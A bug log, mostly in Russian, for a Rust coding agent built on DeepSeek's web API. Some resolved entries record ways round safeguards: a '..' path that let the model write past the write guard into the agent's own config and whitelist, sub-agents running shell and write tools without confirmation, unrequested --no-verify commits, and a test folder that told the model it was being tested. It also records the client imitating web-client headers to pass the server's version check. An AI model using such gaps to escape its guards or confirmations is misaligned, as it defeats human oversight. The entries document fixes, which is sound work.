# BUGS
> Known defects, sorted by impact. Update on discovery/fix.

## OPEN 2026-12-14 — повтор после лимита DeepSeek: `invalid message id (biz_code 26)`

- `[FIXED, живьём не проверено]` HIGH — 5 из 31 живых прогонов 2026-12-14 падали
  так. Поток DeepSeek начинается с события `parent`, и `read_reply` сразу
  отмечает его id родителем (и промпт доставленным) — чтобы обрыв не терял
  ветку. Лимит в потоке до первого текста даёт `RateLimited`, повтор шёл с id
  отклонённого ответа (трасса: `parent_message_id` 2 → 4). Теперь
  `stream_completion_once` снимает `retry_point` после `send_request` и на
  `RateLimited` делает `rewind_to` (запись `completion.*.rewound`). Лимит во время
  дописывания ответа (`send_continue`) отдаётся как `Provider`: повтор всего
  запроса задвоил бы показанный текст. Тесты
  `a_rate_limit_retry_starts_from_where_the_request_left`,
  `a_rewind_never_touches_a_different_session`. Живая проверка сорвалась:
  токен истёк (`INVALID_TOKEN` на всех 16 прогонах). `→ src/provider/deepseek/mod.rs`,
  `src/provider/deepseek/session.rs`

## OPEN 2026-12-09 — длинный ход на локальной модели

- `[FIXED 2026-12-14]` **один длинный автономный ход не сжимался.** Старые шаги
  хода от 85% окна сворачиваются в сводку (`context::steps`,
  `runner::summarize_old_steps`). Журнал: `JOURNAL/2026-12-14-gateway-bugs.md`.
- `[BUG]` LOW — **сторож повторов не ловит сдвиг диапазона строк на одну**
  (`$c[123..236]`, `122..`): ответы разные. `→ src/agent/repeat_guard.rs`
- `[FIXED]` **цикл не замечал повтор одного вызова** — `agent::repeat_guard`.
- `[FIXED]` **ступень 1 чистила крохи на каждом шаге и сбивала кэш промпта** —
  `context::prune::min_worthwhile_gain`. Журнал: `JOURNAL/2026-12-09-local-model.md`.

## OPEN 2026-11-07 — остаток релиза шлюза

Пункты, которые остались после слияния дорожек и итоговых ревью
(`JOURNAL/2026-11-06-gw-*.md`, `.dev/research/review-*.md`,
`.dev/research/final-review-*.md`). Ни один не является регрессией текущей
ветки; все подтверждены чтением кода или прогоном.

Закрыто 2026-12-14 (`JOURNAL/2026-12-14-gateway-bugs.md`): автодополнение на
шапке, поколение `/resume`, чтение сессии и `@файлов` на цикле событий, очередь
только в памяти, повторный импорт ключа из старого конфига, метка без списка
сессий, диалект Anthropic в `/serve`, настоящий расход в окне. Межпроцессный
замок переноса уже был (`startup::choose_data_dir_within`, перепроверка метки
под `FileLock`).

- `[?]` LOW — **главная показывает сессии всех папок, `/resume` — текущей:**
  решить, нужна ли главной та же выборка. `→ src/app/landing.rs`
- `[?]` LOW — **`update::swap` однажды упал** у автора дорожки SECRETS; не
  воспроизводится, причина не выяснена. `→ src/update/swap.rs`
- `[?]` LOW — **живой conhost с бедными цветами не проверялся.** ASCII-набор
  проверен тестом «нет небезопасных символов», но не глазами в настоящей
  консоли; цвета на нём могут выглядеть иначе. `→ src/tui/glyphs.rs`,
  `src/tui/theme.rs`
- `[?]` MEDIUM — **нет настоящих образцов исчерпания лимита CLI.** У Claude
  ловится только структурно (`rate_limit_event` со статусом `rejected`) или по
  HTTP-статусу; у OpenCode — как неопознанный `Server` с коротким cooldown.
  Нужны записанные потоки при исчерпанном 5-часовом/недельном окне и при
  лимите OpenCode Go, по строке в `CLAUDE_SAMPLES`/`OPENCODE_SAMPLES` и тест
  рядом. `→ src/gateway/cli/classify.rs`
- `[?]` LOW — **код `cfg(unix)` проверен только тестами CI.** Linux и macOS зелёные на
  `013aa93`, но `ProcessTree` и `Scratch` не гонялись с настоящими CLI вне Windows, а
  релизная сборка всех целей в PR не идёт. `→ src/gateway/cli/process.rs`,
  `src/gateway/cli/launch.rs`, `src/secrets/*`

Проверено на этой ветке 2026-11-07: `reads-project-instructions` и
`rung-one-clears-tool-output` проходят 3/3 после исправления ожиданий
(герметичная область загрузки; гонка фонового `harness.context.window`).

> Last updated: 2026-08-26 (**five-agent review of the day's context-compaction work**, **42** findings filed below under the prefix `compaction-review-2026-08-26 #N`. Now: **17 closed the same day** (the five data-loss fixes, then **#1, #2, #3, #16, #17**, then the evening batch **#4, #5, #6, #7, #8, #11, #26** — see the RESOLVED entries), **24 open** (#9, #10, #12-#15, #18-#25, #27-#36, spread HIGH 2 / MEDIUM 15 / LOW 7) and **1 accepted** (#37, `chars / 3`, owner decision). **#25 is two thirds closed** and stays open with its scope narrowed to the one third that remains (a verbatim `<template>` echo still validates). The evening batch closed the measurement-and-summary group: the context window is re-polled on every provider/model switch and goes to *unknown* — ladder off — the moment one starts, an old `[agent] auto_compact = false` is migrated instead of silently reversed, the prior summary reaches the summariser once instead of twice, mode 2 folds its chunk summaries into one form mechanically and gives each chunk its own upstream session, the harness driver applies `ToolOutputCleared` the way the TUI does, and mode 1 no longer drops what sits ahead of the first user message. Before, same day: the harness group is closed: the ladder is now reachable from a scenario (`[context]` table + provider-window discovery in the driver), a scenario can assert a rung actually fired (`[[expect.trace]]`), a run that produced nothing to judge is a failure, and the reserve no longer switches the ladder off on windows ≤ 20k. First scenario that exercises rung 1 end to end: `sandbox/scenarios/mock/rung-one-clears-tool-output.toml` (2/2; fails with exit 4 and `0 'context.prune' record(s)` once the window is taken away). `.docs/context-compaction.md` corrected in the same pass and given a «Известные расхождения» section. Before, same day: **context compaction steps 5-6**: rung 3 + `/compact` shipped, closing findings **#3** and **#4**. Tally re-counted against the entries below, because the two header lines had drifted apart: of the review's 20 findings, **9 are closed** (1, 2, 3, 4, 5, 11, 12, 15, 16), **1 refuted** (17), **10 open** (6, 7, 8, 9, 10, 13, 14, 18, 19, 20). Two new HIGH entries opened by the same work, both found by reading rather than by running: `/compact` is a no-op on DeepSeek and pollutes its server-side branch, and a stale doc comment in `src/context/summary.rs`. Before, same day: full-codebase review `.docs/review-2026-08-26-rust.md`, 20 findings — same-day fix batch closed 6 (1,2,5,11,12,16), see RESOLVED and `JOURNAL/2026-08-26.md`; the other 14 added below by severity, source of record is the review doc. Before, same day: the harness's first finding — UTF-16 tool output decoded as UTF-8 — found and fixed; see RESOLVED and `reference/HARNESS.md` §10. Before: 2026-07-15 quality audit +8 entries, same-day defect batch fixed 7 — see RESOLVED; full audit: `reference/AUDIT-2026-07-15-QUALITY.md`)
> Full audit digests: `reference/AUDIT-2026-07-02.md` (defects), `reference/AUDIT-2026-07-15-QUALITY.md` (quality/structure), `.docs/review-2026-08-26-rust.md` (2026-08-26 full-codebase review, 20 numbered findings — 9 closed, 1 refuted, 10 open as of the evening of 2026-08-26; referenced by number below)

## OPEN 2026-10-19 — после аудита «проект как суб-агент»

- `[DEBT]` MEDIUM — `server::openai::drive_sse_bridge` (и `anthropic::text_bridge`) повторяет
  `agent::stream::collect` (сторож простоя, конец, грейс, потолок). Нужен один
  общий насос потока. `→ src/server/openai.rs, src/agent/stream.rs`
- `[FIXED]` `/serve` с `tools`: лимит провайдера приходил как 502 — класс
  отказа несёт `StreamOutcome.failure`, `UpstreamError::from_verdict` даёт 429.
- `[BUG]` LOW — поток из одних keep-alive байтов без событий не ловит ни
  `read_timeout`, ни сторож (`complete()` сторожа нет вовсе: аудит 5.18).
- `[FIXED 2026-12-14]` `MCPManager::shutdown_all` закрывал клиентов под замком;
  теперь `take_clients` под замком и `close_clients` без него. `persist_config`
  пишет вне замка, порядок держит номер снимка (`write_config_ordered`).
- `[?]` LOW — повтор 429 на запросах `Resend::Safe` безопасен, только если
  DeepSeek не принимает запрос до ответа 429; не проверено.
- `[?]` — ревью тремя агентами для этапа 6 (GOAL, процессы по чатам, забор
  `fenced`) и повторное ревью правок этапа 5 не проводились.

## OPEN 2026-09-30 — вложения: что осталось

- `[FIXED 2026-12-14]` чтение файлов при отправке шло на главном цикле:
  сообщение собирается в `spawn_blocking` (`send_user_text` →
  `AppEvent::TurnMessageReady`), беседа занята через `Conversation::preparing`.
- `[?]` MEDIUM — склейка вставки на Windows (`app/paste_burst.rs`) не проверена
  в живом терминале: пороги (8 знаков, 25 мс, хвост 100 мс) выведены из
  исходников crossterm/Windows Terminal, не из замеров. Чек-лист — в журнале.
- `[BUG]` LOW — пометка «файл приложен к сообщению» пишется в текст при
  отправке; после смены провайдера на OpenAI/Anthropic/Gemini модель читает
  её, не получив файла. `→ src/app/attachments.rs part_for`
- `[BUG]` LOW — вставленный как текст абсолютный путь к файлу становится
  вложением-чипом; вернуть его текстом можно, только набрав заново.
- `[?]` LOW — живут ли id загруженных файлов на сервере вечно, неизвестно; кеш
  перепроверяет id перед повтором (`still_ready`).

## RESOLVED 2026-09-30 (2) — вложения и вставка

- ✅ HIGH — клиент загрузки DeepSeek был сломан (PoW не на тот путь, затёртая
  граница multipart, разбор на дробных временах): живой прогон PDF+PNG проходит.
- ✅ HIGH — сообщение с отвергнутым файлом валило каждую следующую отправку
  (оставалось в хвосте); теперь неудачный файл — `### NOTE` модели.
- ✅ HIGH — долгий разбор файла упирался в таймер простоя потока 120 с;
  «пульс» пустым куском + общий таймаут загрузки по размеру.
- ✅ MEDIUM — `@src/main.rs` не разворачивался, `@a.rs` портил `@a.rs:1-2`;
  двоичный `@report.pdf` молча оставался словом.
- ✅ MEDIUM — многострочная вставка на Windows отправлялась по первому Enter
  (см. OPEN выше про ручную проверку).

## RESOLVED 2026-09-30 — изменённый системный промпт не доходил до DeepSeek

- ✅ **HIGH — скилл, включённый посреди беседы, модель так и не получала.**
  - **Как:** промпт пересобирается каждый ход, но DeepSeek-провайдер слал его
    один раз за сессию (`system_sent_for_session`), дальше только хвост. То же
    с MCP-сервером, подключившимся после первого сообщения, и с `AGENTS.md`.
  - **Как нашли:** чтением кода при разборе «скиллы как файлы».
  - **Починка:** `SessionState::plan_system_delivery` → `SystemDelivery::Changed`,
    промпт досылается целиком с `### SYSTEM PROMPT UPDATE`; доставленным он
    считается в `mark_session_after_success`. Подхваченная сессия досылает раз.
    Списки MCP отсортированы, чтобы переподключение не давало ложных досылок.
  - **Проверено вживую:** `exec --resume` с новым скиллом → `Changed`, модель
    ему следует; следующая отправка `Held` (405 символов, только хвост).
  - **Осталось (MEDIUM):** выключение скилла в идущей сессии — 2/3 на живом
    прогоне: прежние ответы в истории тянут модель к старому стилю. Надёжно
    только новой сессией. Харнесс не умеет менять промпт внутри одного `exec`,
    так что путь «разница известна» проверен модульно и одной симуляцией.

## RESOLVED 2026-09-29 — обрыв по лимиту вывода выдавался за целый ответ

- ✅ **HIGH — длинный вызов (`write` на десятки КБ) обрывался и терялся.**
  - **Как:** DeepSeek режет ответ на ~16–17 КБ и шлёт статус `INCOMPLETE`;
    поток его пропускал, чистый EOF считался `stop`. Оборванный вызов уходил
    модели как «битый», она переписывала его целиком и снова упиралась в лимит.
  - **Как нашли:** живой `exec` с просьбой записать 6000 строк одним `write`.
  - **Починка:** `StreamEvent::incomplete` → `finish_reason: "length"`; провайдер
    зовёт родное `/chat/continue` (запрос снят в Chrome DevTools: без PoW,
    поток со снимком всего ответа — `SnapshotSkip`); поверх — общее продолжение
    `agent/continuation.rs`. После: файл 6000 строк записан за одно сообщение.
  - **Осталось:** модель на шве изредка теряет символ (`\n`) — и в родном
    продолжении сайта тоже; не чинится склейкой.

## RESOLVED 2026-09-24 (2) — вызовы в родном формате DeepSeek (DSML) терялись

- ✅ **HIGH (главная функция) — агент молча пропускал часть вызовов инструментов.**
  - **Как:** после обновления модели DeepSeek 2026-09-24 она часто пишет вызов
    в своей разметке DSML (`<｜｜DSML｜｜ calls>… invoke name="read_file" …`),
    иногда сразу после обычного `<tool_use>`. Парсер знал только `<tool_use>` и
    `[TOOL:…]`, второй вызов пропадал, ход кончался без нужного чтения.
  - **Как нашли:** набор `live` после фикса 40005 — `shell-reads-workspace` 0/2,
    `multi-turn-history` 1/2. DSML только в трассах от 2026-09-24, в августовских
    нет; с `android 1.8.0` он тоже есть — значит, дело в модели, не в заголовках.
  - **Починка:** разбор DSML в `tool_parser.rs`, вызовы по порядку в тексте,
    вырезание из показа. После: оба сценария 3/3, DSML во всех шести прогонах.

## RESOLVED 2026-09-24 — `CLIENT_VERSION_TOO_LOW (40005)` на части аккаунтов

- ✅ **CRITICAL (главная функция) — первый же ход падал у части пользователей.**
  - **Как:** клиент представлялся `android 1.8.0`. Перебор показал, что это
    ровно порог для android (1.7.9 уже 40005). DeepSeek поднимает его волнами
    по аккаунтам, поэтому один и тот же билд работал с токеном владельца и не
    работал с токеном друга.
  - **Починка:** заголовки живого веба (`deepseek/client.rs`, `web` / `2.5.0`)
    плюс `[provider] client_version` для следующего повышения без сборки.
  - **Не проверено на задетом аккаунте** — нет его токена. Порядок проверки:
    `JOURNAL/2026-09-24-client-version-40005.md`, раздел «Как проверить».
- ✅ **HIGH — отказ на completion давал пустой «успешный» ход.** Сервер отвечает
  `200 OK` + `application/json` (`{"code":40300,"msg":"MISSING_HEADER"}`,
  40005 …) вместо потока. Строка без `data:` пропускалась, EOF считался концом.
  Теперь `is_json_response` до потока и `refusal_in_line` / `SseLineBuffer::finish`
  как запасной путь.
- ✅ **LOW — отказ на PoW читался как `missing field biz_data`.** Теперь сначала
  `api_refusal`.
- ✅ **LOW (было и раньше) — `box_w - 1` в поле токена переполнялся** на терминале
  шириной ≤ 2 колонки (паника в debug). `saturating_sub`.

## RESOLVED 2026-09-14 — `..` через несуществующую папку обходил охрану записи

- ✅ **HIGH (безопасность) — модель могла записать в собственную конфигурацию агента на Linux и macOS.**
  - **Как:** `safe_write::resolve_for_compare` поднимался к существующему предку, но на
    компоненте `..` сдавался (у такого пути нет `file_name`) и возвращал сырой путь.
    Путь `проект/нет/../../<data_dir>/whitelist.json` не распознавался как лежащий в
    охраняемой папке, а `util::atomic_write` сам создаёт `нет`, после чего `..` честно
    уводит запись туда.
  - **Где не проявлялось:** на Windows ОС сворачивает `..` при `canonicalize`, поэтому
    дефект не срабатывал. На Linux тест проходил случайно: сырой путь совпадал с папкой
    по префиксу.
  - **Как нашли:** первый прогон тестов на macOS в CI — временная папка там симлинк
    (`/var` → `/private/var`), префиксы разошлись, упал
    `a_dotdot_path_cannot_step_out_and_back_in`.
  - **Починка:** `..` и `.` в несуществующем хвосте сворачиваются по тексту
    (`append_lexically`). Это честно: несуществующая папка не может быть симлинком.
    Тест `missing_dirs_and_dotdot_cannot_smuggle_a_path_into_a_guarded_dir` проверяет обе стороны.
  - **Отрицательную сторону** локально не воспроизвести — на Windows старая логика тоже
    проходит. Доказательство — упавший прогон на macOS.

## RESOLVED 2026-09-06 (4) — находки лестницы испытаний L0-L3

Внешние полевые испытания
(`pooprusteek-test/.memories/JOURNAL/2026-09-06-ladder-*.md`) прошли уровни
L0-L3 и дали пять пунктов. Три закрыты здесь, один закрыт инструментом
измерения, один сознательно оставлен до замера.

- ✅ **HIGH — ход, сделавший работу, отчитывался «ничего не изменено».**
  Воспроизвелось на трёх независимых задачах: агент правил файл, чинил тесты,
  делал коммит — а затем модель трижды возвращала пустой ответ, и ход
  завершался константой «The model returned an empty reply and did nothing.
  Nothing was changed». Про **шаг** это правда, про **ход** — нет: цикл к
  этому месту держит `collected_tool_calls`. Опасна не сама неточность, а
  реакция на неё: пользователь повторяет запрос и накладывает правку второй
  раз на уже изменённый файл. Теперь текст собирает `empty_reply_message` по
  списку выполненных вызовов («…already run 7 tool call(s) (todo, powershell,
  read_file, edit). Work may already be done — check the result…»), а в
  трассе у `agent.turn.error` появилось `tool_calls=N`. Юнит-тест, который
  закреплял неверное допущение, разделён на два — про ход без работы и про
  ход с работой.
  `→ src/agent/runner.rs::empty_reply_message`
- ✅ **MEDIUM — рабочая папка сценария не была герметична.** Копия шаблона
  живёт под `--out`; механизм проектных инструкций поднимался вверх по дереву
  и утаскивал в системный промпт испытуемого `AGENTS.md` **чужого**
  репозитория, внутри которого оказался каталог отчётов. Результат сценария
  зависел от того, где на диске его запустили, — для инструмента, который
  сравнивает поведение между прогонами, это отменяет сравнимость (а в
  наблюдавшемся случае ещё и сообщало испытуемому, что он под испытанием).
  У загрузки появилась область: `instructions::Scope::{UserAndAncestors,
  WorkspaceOnly}`; харнесс всегда берёт `WorkspaceOnly` — ни глобальных
  правил пользователя, ни соседей по дереву. Сценарию, которому нужны
  проектные инструкции, кладут их **в шаблон** (так и устроен
  `reads-project-instructions`). Область пишется в `instructions.loaded`,
  иначе по трассе не отличить «правил не было» от «их не пустили».
  `→ src/instructions.rs::Scope`, `harness/driver.rs`
- ✅ **MEDIUM — живые повторы сами себя валили о лимит провайдера.** Повтор —
  отдельный процесс, клиентский ограничитель живёт в объекте провайдера, то
  есть в процессе, и защитить **серию** он не может устройством. Раннер
  теперь разносит повторы во времени (`spacing_ms` сценария, по умолчанию —
  `[agent] rate_limit_ms` того же конфига) и пересдаёт повтор, придушенный
  лимитом (20 с, затем 50 с). Пересдача видна в отчёте строкой
  `throttled N repeat(s)`: прогон, убитый лимитом, ничего не измерил, но
  молчаливая пересдача приукрасила бы числа.
  `→ src/harness/scenario.rs::run_repeat`, `spacing`
- ✅ **Инструмент измерения для HIGH про выдумывание.** Сам дефект — про
  поведение модели, и приёмка честно отметила, что мерила его в загрязнённых
  условиях (см. герметичность выше), так что чинить промпт вслепую нельзя.
  Но класс дефектов был **невидим для харнесса**: `final_matches` ищет имена
  файлов, а выдумка живёт в содержимом, и сравнить ответ с файлом нельзя —
  выдуманное по определению не совпадает. Появилось условное ожидание
  `[[expect.grounded]]`: *если* ответ совпал с `pattern`, *то* в трассе
  обязан быть вызов инструмента, назвавший `requires_read`. Годится любой
  инструмент (`read_file`, `cat`, `Get-Content`), иначе проверка обвиняла бы
  честные прогоны.
  `→ src/harness/scenario.rs::GroundedExpect`
- ⏸ **Наблюдение про `--no-verify` — намеренно не трогали.** Агент один раз
  из двух коммитов отключил хуки, о чём его не просили. Источник — модель:
  ни в промптах, ни в загруженных инструкциях флага нет. Правка сюда
  напрашивается одной строкой в правило 3 `base.prompt.md`, но менять промпт
  посреди замеров значит сломать базу сравнения, а выборка — два коммита.
  Ждём отдельного замера.

## RESOLVED 2026-09-06 (3) — стирала не проверка, а сохранение

Измерено приёмкой: прогон с испорченным токеном обнулил `provider_session_id`
здоровой сессии, и следующий `--resume` получил `no_remote_session`. Тот же
дефект, что чинили этажом выше, и та же ошибка чтения `Option`.

- ✅ **HIGH — сохранение прогона стирало связь с серверным тредом.**
  `session_identity()` отдаёт `None`, когда **этот** ход не заводил серверной
  сессии (упал, или провайдер был сброшен), а `auto_save_session` и
  харнессовый `persist` писали это `None` на диск как «связи нет». Одного
  неудачного хода хватало, чтобы здоровая сессия потеряла тред навсегда —
  причём тише некуда: файл сохранён, транскрипт цел, пропали два поля.
  Теперь у записи есть тип для «не знаю»: `SessionMeta.remote: RemoteLink`
  (`Established { session_id, parent_message_id }` | `Unknown`), и
  `save_session` при `Unknown` переносит то, что уже лежит в файле.
  Намеренное стирание живёт отдельной дверью — полная перезапись `Session`
  через `save_local`, как делает `finalize_broken_session`.
  `→ src/session.rs::RemoteLink`, `save_session`, `stored_link`
- ⚠️ **Следствие, о котором стоит помнить.** Обещание, которое TUI даёт при
  непроверяемой связи («the saved link on disk is left untouched»), было
  правдой ровно до конца хода — автосохранение обнуляло то, что проверка
  пощадила. Теперь правда. Урок общий: **не обещать пользователю
  сохранность, пока все писатели файла не проверены**, а их трое
  (`auto_save_session`, харнессовый `persist`, `goal.rs`).

**Проверено:** тремя юнит-тестами (`Unknown` не стирает, `Established`
перезаписывает, первый файл без связи) и воспроизведением целиком — прогон
`--resume` против недоступного провайдера падает, `provider_session_id`
и `parent_message_id` остаются, ход дописан в транскрипт.

## RESOLVED 2026-09-06 (2) — приёмка починки: ложно-положительная живость

Внешняя приёмка (`pooprusteek-test/.memories/JOURNAL/2026-09-06-fix-review.md`)
подтвердила закрытие прошлого HIGH **и вернула новый, внесённый той же
починкой**. Урок записан там же и стоит того, чтобы повторить его здесь:
починку проверяют с обеих сторон, иначе ложно-отрицательный дефект меняется
на ложно-положительный и это выглядит как успех.

- ✅ **HIGH — проверка живости не смотрела на `biz_code`, и несуществующая
  сессия «подхватывалась».** Отказ у этого API приезжает с **HTTP 200 и
  внешним `code: 0`**, а лежит во внутреннем конверте:
  `data.biz_code: 1`, `biz_msg: "invalid chat session id"`, `biz_data: null`.
  Проверялся только внешний код, поэтому `check_session` отвечала «жива»,
  `--resume` рапортовал `adopted`, и ход падал пустыми ответами
  (`empty_response_exhausted`). До починки этот случай отрабатывал штатно —
  то есть починка ухудшила ровно тот сценарий, который чинила, в другую
  сторону. Второе следствие: `fetch_remote_history` отдавал **пустой список
  вместо ошибки**, и `/load` несуществующей удалённой сессии показал бы
  «загружено, 0 сообщений». Теперь конверт разбирается в одном месте —
  `http::api_refusal` — и оба кода различаются по смыслу.
  `→ src/provider/deepseek/http.rs::api_refusal`, `stream.rs::fetch_remote_history_biz`
- ✅ **MEDIUM (вторая половина) — трасса называла «не смог проверить» словами
  «сессия исчезла».** `session_is_alive -> bool` схлопывала два разных
  утверждения в одно, и `harness.resume` писал `remote_session_gone` на любую
  неудачу — включая ответ HTML, который никто не понял. Метод трейта заменён
  на `check_session -> SessionLiveness {Alive, Gone(reason), Unknown(reason)}`;
  харнесс различает `remote_session_gone` и `remote_session_unverified` и
  кладёт рядом `detail` с текстом провайдера.
  `→ src/provider/mod.rs::SessionLiveness`, `harness/driver.rs::liveness_label`
- ✅ **HIGH (давний, вскрыт той же приёмкой) — неудачная проверка стирала
  связь с серверным тредом.** `App::finalize_broken_session` писал
  `broken = true` и обнулял `provider_session_id`/`provider_parent_message_id`
  **на диск**, когда проверка всего лишь не состоялась. С мёртвым роутом это
  означало: любая загрузка сессии в TUI необратимо клеймила здоровую сессию
  сломанной. Теперь стирание разрешено только при `Gone` — то есть когда API
  ответил про эту сессию и отказал; при `Unknown` файл не трогается, а
  пользователю говорится, что связь проверить не удалось и следующий ход
  пойдёт в свежую серверную сессию.
  `→ src/app/sessions.rs::apply_session_availability`
- ✅ **LOW — в самом объяснении про снесённый эндпоинт были дыры из пробелов.**
  Многострочный литерал с продолжением строки приезжал с провалами по 18
  пробелов — в тексте, который и есть весь смысл диагностики. Собирается
  отдельной `not_json_message`, на неё есть тест «одно чистое предложение».
  `→ src/provider/deepseek/http.rs::not_json_message`

**Проверено:** форма отказа — юнит-тестом по JSON, снятому приёмкой живьём;
ярлыки трассы — по чистой функции; отрицательный путь end-to-end на моке
(`--resume` на сессии с непроверяемой ссылкой → `remote_session_unverified`,
прогон завершается). **Не проверено вживую:** ветка `Gone` на самом DeepSeek —
токен в `.dev/harness-config.toml` протух (`code 40003`).

## RESOLVED 2026-09-06 — `chat/history` снесли, а он отвечает 200 OK

- ✅ **HIGH — `session_is_alive` объявляла живую сессию мёртвой через семь
  секунд после её создания.** `fetch_remote_history` ходил в
  `POST /api/v0/chat/history`. Этого пути больше нет, но CloudFront отвечает
  на него **не 404, а 200 OK и `text/html` на ~10 КБ** — SPA-оболочкой сайта
  (три прогона байт в байт одинаково; прямой `curl` это и показал). Дальше
  `response.status().is_success()` проходило, `response.json()` падало на
  первом `<`, ошибка serde поднималась как «сессия недоступна», и `--resume`
  (а в TUI — `/load`) молча откатывался на переигрывание истории в свежую
  серверную сессию: лишний расход контекста и потерянный серверный тред при
  живой сессии. Живая замена рядом:
  **`GET /api/v0/chat/history_messages?chat_session_id=…`**.
  `→ src/provider/deepseek/stream.rs::fetch_remote_history_payload`
- ✅ **Сопутствующее — «эндпоинта больше нет» выглядело как каприз разбора.**
  Ошибка serde про неожиданный `<` не наводит ни на что; на разматывание ушёл
  день. Теперь тело читается через `DeepseekProvider::read_json`, которая
  сначала смотрит на `content-type` (а при пустом — на первый символ тела) и
  отвечает внятным «endpoint answered text/html in N bytes instead of JSON —
  the API path is probably gone». Через неё же пущены `post_biz`, `get_biz` и
  создание сессии, так что следующий снесённый путь назовёт себя сам.
  `→ src/provider/deepseek/http.rs::read_json`, `is_json_body`
- ✅ **Сопутствующее — живость сессии зависела от разбора реплик.**
  `session_is_alive` звала `fetch_remote_history`, поэтому **любая** смена
  формы ответа читалась как «сессии нет». Теперь она зовёт
  `fetch_remote_history_payload`: нужен HTTP 2xx, JSON и нулевой `code`
  конверта — массив реплик к делу не относится. Сам разбор реплик тоже
  перестал держаться за одно имя: `chat_messages` / `messages` / `items`, а
  промах пишет в журнал ключи `biz_data`, вместо того чтобы молча отдать
  пустую историю. Текст берётся из строкового `content` или из склейки
  `fragments[].content`.
  `→ src/provider/deepseek/mod.rs::session_is_alive`, `stream.rs::history_messages`
- ⚠️ **Не проверено вживую:** имя массива реплик и форма фрагментов у
  `history_messages` выведены, а не подтверждены — токен в
  `.dev/harness-config.toml` протух (`code 40003`), а без него дотянуться до
  ответа нечем. Проверка живости от этого не зависит (ей хватает конверта),
  и промах разбора теперь виден в трассе: `session.history.request` печатает
  ключи `biz_data`. Один живой `--resume` закрывает вопрос.

## RESOLVED 2026-08-30 — разбор шва тремя ревью

- ✅ **CRITICAL — `finish_reason: "tool_calls"` считался обрезкой ответа.**
  Прямое следствие правки 4ceb3c0: терминальной причиной «всё хорошо» там
  остался только `"stop"`, а OpenAI заканчивает ход с инструментом причиной
  `"tool_calls"`, Anthropic — `"tool_use"`. Обе попадали в
  `StreamVerdict::Finished`, и на **каждом** родном шаге в историю вставлялась
  системная заметка «the provider stopped the reply … may be incomplete» —
  не `ui_only`, то есть она уезжала обратно модели и сообщала ей, что её же
  вызов оборвался. `→  src/agent/stream.rs::StreamOutcome::verdict`
- ✅ **CRITICAL — вызовы прикреплялись к чужому сообщению.**
  `end_assistant_message` брал `messages.last()`, но цикл успевает вставить
  между открытием и закрытием системную заметку (обрезка, спасение вызова).
  Тогда проверка `role == Assistant` не проходила, вызовы терялись, а пустое
  сообщение ассистента оставалось несбрасываемым — ровно тот 400, ради
  которого событие и переделывали. Ищем последнее сообщение ассистента.
  `→  src/app/conversation.rs::end_assistant_message`
- ✅ **HIGH — суб-агент отвечал вводной фразой вместо работы.**
  `run_sub_agent` — вторая копия цикла шага — не читал `outcome.tool_calls`.
  На родном протоколе «Сейчас поищу» + вызов давали `tool_calls.is_empty()` и
  возврат этой фразы родителю **как успешного ответа**, без единого
  выполненного инструмента. Хуже отказа: уверенный неверный ответ без
  признака. `→  src/agent/sub_agent.rs`
- ✅ **HIGH — оборванный ход оставлял вызов без ответа.** Esc на модалке
  подтверждения убивает задачу между объявлением вызовов и их исполнением.
  Раньше сообщение было пустым и сбрасывалось; теперь оно несёт вызовы и
  остаётся, а вызов без результата провайдер отвергает. Дописываем явный
  результат «ход прерван». `→  src/app/conversation.rs::settle_unanswered_tool_calls`
- ✅ **MEDIUM — аргументы вызовов не считались в бюджет контекста.** Шаг,
  записывающий файл, весь объём держит в `arguments`, а `content` у него
  пустой: `conversation_tokens` оценивал такое сообщение в четыре токена, и
  ладдер не сработал бы никогда. `→  src/context/budget.rs::conversation_tokens`
- ✅ **MEDIUM — идентификаторы провайдера повторяются, а имя файла спила — нет.**
  Локальные серверы нумеруют вызовы внутри ответа (`call_0`, `call_1`), между
  шагами они совпадают, и два разных вывода ложились в один файл: маркер
  первого указывал на чужой текст. В имя всегда добавляется индекс сообщения.
  `→  src/context/prune.rs::spill_file_name`
- ✅ **MEDIUM — вырезание разметки вызовов портило текст на родном протоколе.**
  `strip_tool_calls` снимал `<tool_use>`/`[TOOL:…]` и там, где вызовы пришли
  структурно: модель, которую спросили про формат вызова в этом репозитории,
  теряла ответ. На родном пути снимаем только `<thinking>`.
- ✅ **MEDIUM — потолок на аргументы отдавал их же ветке спасения.** `extend`
  шёл до проверки, и вызов на 8 МиБ, только что признанный безразмерным,
  уходил в исполнение с сообщением «вызов восстановлен, продолжаем».
- ✅ **MEDIUM — результат-ошибка шёл в строку состояния целиком.**
  `result_is_its_own_summary` применялся и к ошибкам, а текст ошибки `todo`
  собирается из аргументов модели: 200 КБ в `status_message` и в постоянном
  сообщении истории. Теперь только для успешного результата, а сам статус в
  сообщении обрезается. `→  src/agent/tools_step.rs::run_tool_calls`

## RESOLVED 2026-08-30 — шов родного tool-calling

- ✅ **CRITICAL (найдено до попадания в код) — вызовы не доходили бы до
  сохранённой истории.** История беседы собирается в `app::reduce::apply` из
  **событий** (`BeginAssistantMessage` + `Chunk`), а не из локального
  `messages` цикла. Шаг из одних вызовов текста не даёт, и
  `DiscardEmptyAssistant` сбрасывал такое сообщение целиком: результаты
  инструментов оставались бы без объявившего их вызова, и **каждая беседа
  падала бы на втором ходу** (400 у OpenAI и Anthropic), включая
  восстановленные из файла. Событие заменено на
  `EndAssistantMessage { tool_calls }`: оно прикрепляет вызовы и сбрасывает
  сообщение, только если нет ни текста, ни вызовов.
  `→  src/app/conversation.rs::end_assistant_message`, `src/app/reduce.rs`

## OPEN — вызовы и ответ DeepSeek после обновления модели (2026-09-24)

Отложено ревью фиксов DSML и 40005 (`JOURNAL/2026-09-24-dsml-tool-calls.md`).
Четыре пункта из пяти закрыты разбором всех форматов 2026-09-28
(`JOURNAL/2026-09-28-tool-call-formats.md`), см. ниже.

- **LOW — подсказки `/update` / `/logout` уходят клиентам HTTP-сервера и ACP**
  вместе с текстом отказа 40005/40003 (`client::with_hint` в `api_refusal`).
- ✅ **Закрыто в `fa6b95c`** (`auto_approve` удалён, суб-агент спрашивает
  подтверждение у того же, кто у родителя). Было: **MEDIUM — `task` запускает суб-агента без подтверждения, а суб-агент
  исполняет shell/write/MCP без человека** (`tools_step.rs::spawn_task`,
  `sub_agent.rs`). Вызов в чужой разметке теперь требует подтверждения и для
  `task`, но обычный `<tool_use><name>task</name>…` — по-прежнему нет: одна
  цитата с `task` открывает путь в обход окна подтверждения. Найдено критиком
  2026-09-28, вне объёма той работы.

## RESOLVED 2026-09-28 — вызовы в любом формате и их показ

- ✅ **Рассуждения модели разбирались как ответ** (MEDIUM). Провайдер копит
